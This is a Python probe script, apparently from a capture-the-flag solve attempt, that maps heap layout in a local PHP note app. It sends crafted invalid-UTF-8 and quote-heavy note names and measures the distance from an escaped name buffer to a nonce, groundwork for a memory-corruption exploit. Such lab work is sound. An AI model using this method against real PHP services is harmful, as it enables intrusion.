#!/usr/bin/env python3
"""Concise local probe for attempt-gpt-10's new lane.

Requires the local Apache harness from this attempt to be running on 127.0.0.1:18080
(`apache2 -f solve/attempt-gpt-10/apache-local.conf -k start`).  It uses the
instrumented diag_view.php copy, not the handout files, to print Zend string
addresses for the real view.php allocation order.
"""
import json
import os
import re
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://127.0.0.1:18080"
NOTE_DIR = "/tmp/folio-notes"
ID = "a" * 32


def request(path: str, data: bytes | None = None, headers: dict[str, str] | None = None) -> tuple[int, dict, bytes]:
    req = urllib.request.Request(BASE + path, data=data, headers=headers or {})

    class NoRedirect(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, req, fp, code, msg, hdrs, newurl):
            return None

    opener = urllib.request.build_opener(NoRedirect)
    try:
        with opener.open(req, timeout=3) as resp:
            return resp.status, dict(resp.headers), resp.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read()


def parse_diag(body: bytes) -> dict[str, tuple[int, int]]:
    out: dict[str, tuple[int, int]] = {}
    for line in body.decode("latin1", "replace").splitlines():
        parts = line.split()
        if len(parts) == 3 and re.fullmatch(r"[0-9a-fA-F]+", parts[2]):
            out[parts[0]] = (int(parts[1]), int(parts[2], 16))
    return out


def write_note(decoded_name: str, decoded_memo: str) -> None:
    os.makedirs(NOTE_DIR, exist_ok=True)
    with open(os.path.join(NOTE_DIR, ID + ".json"), "w", encoding="utf-8") as f:
        json.dump({"name": decoded_name, "memo": decoded_memo, "created_at": 1}, f, separators=(",", ":"))


def diag(decoded_name: str, decoded_memo: str, extra: list[tuple[str, str]] | None = None) -> dict[str, tuple[int, int]]:
    write_note(decoded_name, decoded_memo)
    params = [("id", ID), ("carry", "C" * 54)] + (extra or [])
    status, headers, body = request("/diag_view.php?" + urllib.parse.urlencode(params))
    if status != 200:
        raise RuntimeError(f"diag_view returned HTTP {status}: {body[:120]!r}")
    return parse_diag(body)


def max_escaped_output_for_decoded_length(length: int) -> int:
    # A note name is capped at 520 input bytes by draft.php. Invalid UTF-8 bytes
    # can become U+FFFD (3 bytes decoded), while quotes still expand 1 -> 6 in folio.
    if length <= 520:
        return 6 * length
    q = max(0, (1560 - length) // 2)  # max quotes after using invalid bytes to reach this decoded length
    return length + 5 * q


def main() -> None:
    # Verify draft.php's invalid UTF-8 expansion through the real storage path.
    payload = b"name=" + urllib.parse.quote_from_bytes(b"\xff" * 520).encode() + b"&memo=&slot=s"
    status, headers, _ = request("/draft.php", payload, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    stored_id = re.search(r"id=([a-f0-9]{32})", loc)
    if stored_id:
        status, _, body = request("/diag_view.php?" + urllib.parse.urlencode({"id": stored_id.group(1), "carry": "C"}))
        stored = parse_diag(body)
        print(f"draft invalid-UTF8 expansion: decoded name length = {stored.get('name', (None,))[0]}")
    else:
        print(f"draft invalid-UTF8 expansion: could not parse Location from status={status}, Location={loc!r}")

    cases = [
        ("tiny same-bin", "N" * 32, "M" * 32, []),
        ("prior query-adjacent layout", "N" * 112, "M" * 112, [("g", "Q" * 39)]),
        ("max original name", "N" * 520, "M" * 64, []),
        ("max decoded invalid-UTF8 name", "\ufffd" * 520, "M" * 64, []),
    ]
    for label, name, memo, extra in cases:
        d = diag(name, memo, extra)
        nonce_len, nonce = d["nonce"]
        fn_len, fn = d["fn"]
        dist_to_value = nonce - fn
        dist_to_header = nonce - 24 - fn
        max_out = max_escaped_output_for_decoded_length(fn_len)
        print(
            f"{label}: fn_len={fn_len}, nonce-fn={dist_to_value}, "
            f"nonce_header-fn={dist_to_header}, max_escaped_output={max_out}"
        )
        if "get_g" in d:
            glen, gaddr = d["get_g"]
            print(f"  get_g tail-to-nonce gap = {nonce - (gaddr + glen)}")


if __name__ == "__main__":
    main()
